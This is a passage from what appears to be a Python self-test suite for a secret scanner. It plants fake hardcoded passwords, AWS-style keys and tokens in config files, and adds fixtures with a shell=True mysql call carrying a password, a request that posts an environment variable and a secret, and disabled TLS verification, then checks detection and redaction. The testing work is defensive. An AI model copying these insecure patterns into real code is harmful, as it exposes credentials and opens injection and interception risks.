        'PASSWORD_POLICY = os.getenv("PASSWORD_POLICY", "min12-upper-lower-digit")\n'),
    'deploy/models.env': 'TOKENIZER=Qwen/Qwen3-8B-Instruct\nTOKENIZER_PATH=models/qwen3/tokenizer.json\n',
    'docs/auth.md': 'password_hash=argon2id-v19-m65536-t3-p4\n',
}


def check_14c():
    """第二轮复查：反斜杠默认值不漏、空键不吞下一行、名字带 SHARED / CACHE 的真密钥、shell 脚本、PASS、点号令牌、XML、误报、耗时。"""
    import time
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD14C, **GOOD14C}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json'], capture_output=True, text=True)
        try:
            findings = json.loads(out.stdout)
        except ValueError:
            print('第二轮复查用例：扫描器没有正常输出：', out.stderr.strip()[:300])
            return False
        texts = [out.stdout, subprocess.run([sys.executable, str(SCAN), '--root', str(root)], capture_output=True,
                                            text=True).stdout]
        base = root / 'b.json'
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--write-baseline', '--baseline', str(base)],
                       capture_output=True, text=True)
        texts.append(base.read_text(encoding='utf-8') if base.is_file() else '')
        found = {(f['rule'], f['file']) for f in findings}
        missing = sorted(EXPECT14C - found)
        names_found = {f['evidence'].split(' = ')[0] for f in findings if f['file'] == 'app/names.py'}
        missing += [('名字', n) for n in NAMES14C if n not in names_found]
        line_ok = any(f['file'] == 'deploy/after_empty.env' and f['line'] == 2 for f in findings)
        noisy = sorted({(f['rule'], f['file'], f['line']) for f in findings
                        if f['rule'].startswith('secret') and f['file'] in GOOD14C})
        leaked = sorted({name for name, v in V14C.items() for t in texts for i in range(len(v) - 7) if v[i:i + 8] in t})
        # speed: many keys in one .env must stay linear (an earlier draft took minutes)
        big = root / 'big' / '.env'
        big.parent.mkdir()
        big.write_text(''.join(f'KEY_{i}_TOKEN={_b64("big" + str(i), 32)}\n' for i in range(15000)), encoding='utf-8')
        started = time.time()
        subprocess.run([sys.executable, str(SCAN), '--root', str(big.parent), '--json'], capture_output=True, text=True)
        took = time.time() - started
        if missing:
            print('第二轮复查用例没抓到：', missing)
        if not line_ok:
            print('空键下一行的密钥应该报在第 2 行')
        if noisy:
            print('第二轮复查用例误报：', noisy)
        if leaked:
            print('第二轮复查用例的密钥值出现在输出或基线里：', leaked)
        if took > 30:
            print(f'1.5 万行的 .env 扫了 {took:.0f} 秒（应该是线性的，几秒钟）')
        ok = not missing and line_ok and not noisy and not leaked and took <= 30
    print(f'1.4 第二轮复查用例（反斜杠、空键、名字、shell、PASS、点号令牌、XML、误报，1.5 万行 .env {took:.1f} 秒）：'
          + ('通过' if ok else '没通过'))
    return ok


# ------------------------------------------------------------------ 1.4 review round 3
def _chars(word, n, alphabet):
    data = b''
    i = 0
    while len(data) < n:
        data += hashlib.sha512(f'{word}-{i}'.encode()).digest()
        i += 1
    return ''.join(alphabet[b % len(alphabet)] for b in data[:n])


_AWS_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789/+'
_PW_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
AWS14D = [_chars(f'aws{i}', 40, _AWS_ALPHABET) for i in range(400)]
V14D = {
    'slash_pw': '/'.join(_chars(f'slash{i}', 7, _PW_ALPHABET) for i in range(3)),
    'file_enc': _hex('file_enc'), 'content_enc': _hex('content_enc'), 'object_access': _uuid('object_access'),
    'backup_file': _hex('backup_file'),
    'xml_a': _chars('xml_a', 10, _PW_ALPHABET), 'xml_b': _chars('xml_b', 10, _PW_ALPHABET),
    'smtp_quoted': _chars('smtp_q', 20, _PW_ALPHABET) + '#!',
    'yaml_head': _chars('yaml_head', 7, _PW_ALPHABET), 'yaml_tail': _chars('yaml_tail', 15, _PW_ALPHABET),
    'other_token': _b64('other_token', 40),
    'quoted_escape': _chars('qe1', 10, _PW_ALPHABET) + '\\"' + _chars('qe2', 6, _PW_ALPHABET) + "'" + _chars('qe3', 8, _PW_ALPHABET),
    'xml_attr': _b64('xml_attr', 32), 'resx': _b64('resx', 32), 'web_config': _b64('web_config', 32),
}
BAD14D = {
    'app/slash.py': ('import os, subprocess\n'
                     f'subprocess.run("mysql -uroot -p" + os.getenv("DB_PASSWORD", "{V14D["slash_pw"]}"), shell=True)\n'),
    'deploy/slash.env': f'DB_PASSWORD={V14D["slash_pw"]}\n',
    'app/enc.py': (f'FILE_ENCRYPTION_KEY = "{V14D["file_enc"]}"\nCONTENT_ENCRYPTION_KEY = "{V14D["content_enc"]}"\n'
                   f'OBJECT_STORE_ACCESS_KEY = "{V14D["object_access"]}"\n'),
    'deploy/backup.env': f'BACKUP_FILE_KEY={V14D["backup_file"]}\n',
    'android/spaced.xml': f'<string name="api_key">{V14D["xml_a"]}  {V14D["xml_b"]}</string>\n',
    'app/smtp_quoted.py': f'SMTP_PASS = "{V14D["smtp_quoted"]}"; DEBUG = True\n',
    'deploy/flow.yaml': f'cfg: {{DB_PASSWORD: {V14D["yaml_head"]}){V14D["yaml_tail"]}, other_token: {V14D["other_token"]}}}\n',
    'app/escaped.py': ('import os, requests\n'
                       f'SHARED_SECRET = "{V14D["quoted_escape"]}"\n'
                       f'requests.post(u, data={{"k": os.environ["X"], "s": "{V14D["quoted_escape"]}"}})\n'),
    'android/attrs.xml': f'<string name="api_key" translatable="false">{V14D["xml_attr"]}</string>\n',
    'dotnet/Resources.resx': f'<data name="ApiSecret" xml:space="preserve">\n  <value>{V14D["resx"]}</value>\n</data>\n',
    'dotnet/web.config': f'<appSettings><add key="ApiSecret" value="{V14D["web_config"]}" /></appSettings>\n',
    'deploy/aws.env': ''.join(f'AWS_SECRET_ACCESS_KEY_{i}={k}\n' for i, k in enumerate(AWS14D)),
    'app/aws.py': 'import os\n' + ''.join(f'K{i} = os.getenv("AWS_SECRET_ACCESS_KEY", "{k}")\n' for i, k in enumerate(AWS14D)),
}
EXPECT14D = {
    ('secret_env_default', 'app/slash.py'), ('secret_unquoted_value', 'deploy/slash.env'),
    ('secret_unquoted_value', 'deploy/backup.env'), ('secret_high_entropy_literal', 'app/smtp_quoted.py'),
    ('secret_unquoted_value', 'deploy/flow.yaml'), ('secret_config_value', 'android/attrs.xml'),
    ('secret_config_value', 'dotnet/Resources.resx'), ('secret_config_value', 'dotnet/web.config'),
}
NAMES14D = ('FILE_ENCRYPTION_KEY', 'CONTENT_ENCRYPTION_KEY', 'OBJECT_STORE_ACCESS_KEY')
GOOD14D = {
    'app/ids.py': ('import os\n'
                   f'COMMIT = os.getenv("COMMIT_SHA", "{_hex("commit_sha", 40)}")\n'
                   f'BUILD = os.getenv("BUILD_ID", "{_uuid("build_id")}")\n'
                   'MODELS = os.getenv("MODEL_DIR", "models/qwen3/Qwen3-8B-Instruct")\n'),
}


def _windows(text, n=8):
    return {text[i:i + n] for i in range(len(text) - n + 1)}


def check_14d():
    """第三轮复查：带斜杠的密码和 AWS 式密钥、加密密钥的名字、XML 空格和属性、带引号的 *_PASS、分隔符、转义引号。"""
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD14D, **GOOD14D}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json'], capture_output=True, text=True)
        try:
            findings = json.loads(out.stdout)
        except ValueError:
            print('第三轮复查用例：扫描器没有正常输出：', out.stderr.strip()[:300])
            return False
        texts = [out.stdout, subprocess.run([sys.executable, str(SCAN), '--root', str(root)], capture_output=True,
                                            text=True).stdout]
        base = root / 'b.json'
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--write-baseline', '--baseline', str(base)],
                       capture_output=True, text=True)
        texts.append(base.read_text(encoding='utf-8') if base.is_file() else '')
        seen = set()
        for t in texts:
            seen |= _windows(t)
        secrets_all = list(V14D.items()) + [(f'aws{i}', k) for i, k in enumerate(AWS14D)]
        leaked = sorted({name for name, v in secrets_all for i in range(len(v) - 7) if v[i:i + 8] in seen})
        found = {(f['rule'], f['file']) for f in findings}
        missing = sorted(EXPECT14D - found)
        names_found = {f['evidence'].split(' = ')[0] for f in findings if f['file'] == 'app/enc.py'}
        missing += [('名字', n) for n in NAMES14D if n not in names_found]
        for rel in ('deploy/aws.env', 'app/aws.py'):
            lines = {f['line'] for f in findings if f['file'] == rel and f['rule'].startswith('secret')}
            if len(lines) < len(AWS14D):
                missing.append((rel, f'{len(lines)}/{len(AWS14D)}'))
        noisy = sorted({(f['rule'], f['file'], f['line']) for f in findings
                        if f['rule'].startswith('secret') and f['file'] in GOOD14D})
        if missing:
            print('第三轮复查用例没抓到：', missing)
        if noisy:
            print('第三轮复查用例误报：', noisy)
        if leaked:
            print('第三轮复查用例的密钥值出现在输出或基线里：', leaked[:10], f'（共 {len(leaked)} 个）')
        ok = not missing and not noisy and not leaked
    print('1.4 第三轮复查用例（带斜杠的密码、400 个 AWS 式密钥、加密密钥名、XML、*_PASS、分隔符、转义引号）：'
          + ('通过' if ok else '没通过'))
    return ok


# ------------------------------------------------------------------ 1.4 review round 4
V14E = {
    'cb_token': _chars('cb_token', 32, _PW_ALPHABET), 'md_key': _chars('md_key', 32, _PW_ALPHABET),
    'ini_pw': _chars('ini_pw', 32, _PW_ALPHABET),
    'nl_a': _chars('nl_a', 10, _PW_ALPHABET), 'nl_b': _chars('nl_b', 12, _PW_ALPHABET) + '#!',
    'tab_a': _chars('tab_a', 28, _PW_ALPHABET), 'tab_b': _chars('tab_b', 14, _PW_ALPHABET) + '%^',
    'digits_tail': _chars('digits_tail', 15, _PW_ALPHABET), 'other40': _chars('other40', 40, _PW_ALPHABET),
}
BAD14E = {
    'web/callback.json': ('{"cb":"https://x.invalid/cb?access_token=' + V14E['cb_token'] +
                          '&state=1","docs":"https://docs.invalid/"}\n'),
    'docs/login.md': f'[log in](https://x.invalid/login?api_key={V14E["md_key"]}&next=https://x.invalid/home)\n',
    'deploy/db.ini': f'conn=host=db;password={V14E["ini_pw"]};url=http://db.local/x\n',
    'deploy/newline.env': f'DB_PASSWORD={V14E["nl_a"]}\\n{V14E["nl_b"]}\n',
    'docs/notes.md': (f'Example: `SHARED_SECRET={V14E["tab_a"]}\\t{V14E["tab_b"]}` and token '
                      f'{V14E["tab_a"]}\\t{V14E["tab_b"]}\n'),
    'deploy/digits.yaml': (f'cfg: {{password: 1234567){V14E["digits_tail"]}, other_token: {V14E["other40"]}}}\n'),
}
EXPECT14E = {
    ('secret_unquoted_value', 'web/callback.json'), ('secret_unquoted_value', 'docs/login.md'),
    ('secret_unquoted_value', 'deploy/db.ini'), ('secret_unquoted_value', 'deploy/newline.env'),
    ('secret_unquoted_value', 'docs/notes.md'),
}
# one long line without blanks: every match must stay cheap (an earlier draft took 40 s for 100 KB)
LONG14E = {
    'long/keys.txt': 'api_key=abcdefgh&' * 6000 + '\n',
    'long/tokens.md': ('token=' + _chars('long_md', 20, _PW_ALPHABET) + ';') * 4000 + '\n',
    'long/pw.ini': ('password=' + _chars('long_ini', 20, _PW_ALPHABET) + ',') * 3500 + '\n',
}


def check_14e():
    """第四轮复查：同一行后面有网址的密钥、字面的 \\n / \\t、数字开头的值不漏，长行不按平方级变慢。"""
    import time
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in BAD14E.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json'], capture_output=True, text=True)
        try:
            findings = json.loads(out.stdout)
        except ValueError:
            print('第四轮复查用例：扫描器没有正常输出：', out.stderr.strip()[:300])
            return False
        texts = [out.stdout, subprocess.run([sys.executable, str(SCAN), '--root', str(root)], capture_output=True,
                                            text=True).stdout]
        base = root / 'b.json'
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--write-baseline', '--baseline', str(base)],
                       capture_output=True, text=True)
        texts.append(base.read_text(encoding='utf-8') if base.is_file() else '')
        seen = set()
        for t in texts:
            seen |= _windows(t)
        leaked = sorted({name for name, v in V14E.items() for i in range(len(v) - 7) if v[i:i + 8] in seen})
        missing = sorted(EXPECT14E - {(f['rule'], f['file']) for f in findings})
        slow = []
        for rel, body in LONG14E.items():
            one = root / 'long1' / rel
            one.parent.mkdir(parents=True, exist_ok=True)
            one.write_text(body, encoding='utf-8')
            started = time.time()
            subprocess.run([sys.executable, str(SCAN), '--root', str(one.parent), '--json'], capture_output=True, text=True)
            took = time.time() - started
            if took > 8:
                slow.append((rel, round(took, 1)))
            one.unlink()
        if missing:
            print('第四轮复查用例没抓到：', missing)
        if leaked:
            print('第四轮复查用例的密钥值出现在输出或基线里：', leaked)
        if slow:
            print('一行 100KB 没有空白的文本扫得太慢（秒）：', slow)
        ok = not missing and not leaked and not slow
    print('1.4 第四轮复查用例（同行网址、字面 \\n / \\t、数字开头、长行耗时）：' + ('通过' if ok else '没通过'))
    return ok


def _leaks(text):
    """True when any 8 characters in a row of any fake secret show up (a cut-off half secret counts too)."""
    return any(secret[i:i + 8] in text for secret in SECRETS for i in range(len(secret) - 7))


def main():
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD, **GOOD}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json', '--extra-local', 'requests', 'yaml'],
                             capture_output=True, text=True)
        try:
            findings = json.loads(out.stdout)
        except ValueError:
            print(f'扫描器没有正常输出（退出码 {out.returncode}）：{out.stderr.strip()[:300]}')
            print('自测失败')
            return 1
        rules = {f['rule'] for f in findings}
        missing = EXPECT_RULES - rules
        noisy = [f for f in findings if f['file'] in GOOD]
        outputs = {'--json': out.stdout,
                   '文本输出': subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                          capture_output=True, text=True).stdout}
        outputs['--json --baseline <目录>/n.json'] = subprocess.run(
            [sys.executable, str(SCAN), '--root', str(root), '--json', '--baseline', str(root / 'n.json'),
             '--extra-local', 'requests', 'yaml'], capture_output=True, text=True).stdout
        leaked = [name for name, text in outputs.items() if _leaks(text)]
        found = {(f['rule'], f['file']) for f in findings}
        redaction_ok = all(pair in found for pair in (
            ('secret_high_entropy_literal', 'config/leak.json'), ('secret_high_entropy_literal', 'app/creds.py'),
            ('secret_high_entropy_literal', 'app/long_line.py'), ('secret_github_token', 'app/long_line.py'),
            ('tls_verify_false', 'app/unnamed.py'), ('secret_high_entropy_literal', 'ios/Keys.swift')))
        named = {f['evidence'] for f in findings if f['rule'] == 'secret_high_entropy_literal'}
        redaction_ok = redaction_ok and {'signing_key = Hj4k…', 'my_credential = Zq8w…'} <= named
        readable_ok = any(all(word in f['source'] for word in READABLE) for f in findings if f['file'] == 'app/readable.py')
        # the parts that are not secrets stay readable: URL paths and code expressions are not swallowed
        misc = ' '.join(f['source'] for f in findings if f['file'] == 'app/misc.py')
        readable_ok = readable_ok and 'example.invalid/item/' in misc and 'hashlib.sha256(pw.encode())' in misc
        ops2 = ' '.join(f['source'] for f in findings if f['file'] == 'app/ops2.py')
        readable_ok = readable_ok and '-a $REDIS_PASS' in ops2               # a variable is not a secret
        if not readable_ok:
            print('普通代码被打码误伤了（这些应该原样保留：', ' / '.join(READABLE), '/ 网址路径 / hashlib 表达式 / $变量）')
        chain_ok = any(f['file'] == 'app/chain.py' for f in findings)
        if not chain_ok:
            print('嵌套很深的文件让扫描中途失败了')
        redaction_ok = redaction_ok and chain_ok and ('secret_high_entropy_literal', 'app/typed.py') in found
        typed_ok = {('secret_high_entropy_literal', 'ios/Typed.swift'), ('secret_high_entropy_literal', 'app/flask_app.py')} <= found
        # the id must not be a hash of the unscrubbed call (that would let anyone test guesses of the password)
        call = f'requests.post(url, data={{"password": "{FAKE_GUESS}"}}, verify=False)'
        raw_hash = hashlib.sha256(ast.unparse(ast.parse(call).body[0].value).encode()).hexdigest()[:16]
        oracle_ok = all(f.get('expression') != raw_hash for f in findings)
        if not typed_ok:
            print('没报出带类型声明的 Swift 密钥或 b"…" 写法的密钥')
        if not oracle_ok:
            print('指纹是用没打码的代码算的，可以拿来验证口令猜测')
        redaction_ok = redaction_ok and typed_ok and oracle_ok
        if not redaction_ok:
            print('打码用例没有按预期报出（signing_key / *_credential / 长行截断 / 无名随机串 / .swift）：',
                  sorted(pair for pair in found if pair[0].startswith(('secret', 'tls'))), sorted(named))
        alias_ok = {('command_shell', 'app/leaky.py'), ('dynamic_code_or_pickle', 'app/leaky.py'),
                    ('sql_dynamic_variable', 'app/leaky.py')} <= {(f['rule'], f['file']) for f in findings}
        ok = out.returncode == 1 and not missing and not noisy and not leaked and alias_ok and redaction_ok and readable_ok
        if not alias_ok:
            print('没认出 import ... as 别名或带类型注解的 SQL 变量')
        print('发现的规则：', ', '.join(sorted(rules)))
        if missing:
            print('没抓到：', ', '.join(sorted(missing)))
        if noisy:
            print('误报（安全写法被报了）：', [(f['rule'], f['file'], f['line']) for f in noisy])
        if leaked:
            print('这些输出里出现了完整的密钥值（应该打码）：', leaked)
        # baseline round trip: write, fill reasons, re-scan -> exit 0
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--write-baseline', '--extra-local', 'requests', 'yaml'],
                       capture_output=True, text=True, check=True)
        base = root / '.security-scan-baseline.json'
        data = json.loads(base.read_text(encoding='utf-8'))
        still_todo = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                    capture_output=True, text=True).returncode
        for entry in data['reviewed']:
            entry['reason'] = '自测：样例代码'
        base.write_text(json.dumps(data, ensure_ascii=False), encoding='utf-8')
        clean = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                               capture_output=True, text=True).returncode
        base_leak = _leaks(base.read_text(encoding='utf-8'))
        # all reviewed now: only --all still shows them, and it must not show any secret either
        for flags in (['--all'], ['--all', '--json']):
            shown = subprocess.run([sys.executable, str(SCAN), '--root', str(root), *flags, '--extra-local', 'requests', 'yaml'],
                                   capture_output=True, text=True).stdout
            if _leaks(shown) or len(shown) < 200:
                print(' '.join(flags), '的输出里出现了密钥值，或者没有列出已复查的发现')
                ok = False
        todo_variants = []
        for reason in ('TODO: 还没看', 'todo 待查', None, ''):
            for entry in data['reviewed']:
                entry['reason'] = reason
            base.write_text(json.dumps(data, ensure_ascii=False), encoding='utf-8')
            todo_variants.append(subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                                capture_output=True, text=True).returncode)
        base.write_text('{broken', encoding='utf-8')
        broken = subprocess.run([sys.executable, str(SCAN), '--root', str(root)], capture_output=True, text=True).returncode
        typo = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--dirs', 'no_such_dir'],
                              capture_output=True, text=True).returncode
        ok = (ok and still_todo == 1 and clean == 0 and not base_leak and todo_variants == [1, 1, 1, 1]
              and broken == 3 and typo == 2)
        print('基线：理由为 TODO 时仍算未复查' + ('（对）' if still_todo == 1 else '（错）') +
              '；补写理由后通过' + ('（对）' if clean == 0 else '（错）') +
              '；基线文件里没有密钥' + ('（对）' if not base_leak else '（错）') +
              '；「TODO: …」/null/空 仍算未复查' + ('（对）' if todo_variants == [1, 1, 1, 1] else f'（错 {todo_variants}）') +
              '；坏基线退出码 3' + ('（对）' if broken == 3 else f'（错 {broken}）') +
              '；--dirs 写错退出码 2' + ('（对）' if typo == 2 else f'（错 {typo}）'))
    ok = check_14() and ok
    ok = check_14b() and ok
    ok = check_14c() and ok
    ok = check_14d() and ok
    ok = check_14e() and ok
    print('自测通过' if ok else '自测失败')
    return 0 if ok else 1


if __name__ == '__main__':
    raise SystemExit(main())
